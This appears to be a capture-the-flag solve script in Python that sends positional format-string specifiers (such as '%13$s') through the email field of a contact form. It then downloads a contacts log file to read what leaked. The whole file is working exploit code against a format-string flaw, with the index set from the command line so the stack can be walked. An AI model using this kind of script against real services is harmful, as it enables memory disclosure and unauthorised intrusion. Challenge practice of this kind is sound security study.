import socket, time, re, sys

HOST="worker01.flag4jobs.live"; PORT=12582
def post(payload):
    body=b"email="+payload
    raw=(b"POST /contact-us HTTP/1.1\r\nHost: x\r\nContent-Type: application/x-www-form-urlencoded\r\n"
         b"Content-Length: "+str(len(body)).encode()+b"\r\nConnection: close\r\n\r\n"+body)
    s=socket.create_connection((HOST,PORT),5); s.sendall(raw)
    s.settimeout(1)
    try:
        while s.recv(4096): pass
    except: pass
    s.close()
def getlog():
    req=b"GET /assets/logs/contacts.log HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n"
    s=socket.create_connection((HOST,PORT),5); s.sendall(req)
    data=b""
    s.settimeout(2)
    try:
        while True:
            c=s.recv(65536)
            if not c: break
            data+=c
    except socket.timeout: pass
    s.close()
    return data

idx=int(sys.argv[1]) if len(sys.argv)>1 else 13
spec=("%"+str(idx)+"$s").encode()
post(spec)
time.sleep(0.2)
log=getlog()
# find last occurrence
text=log.decode(errors='replace')
# extract after last "We will contact you at '"
i=text.rfind("We will contact you at '")
seg=text[i:]
print(repr(seg[:200]))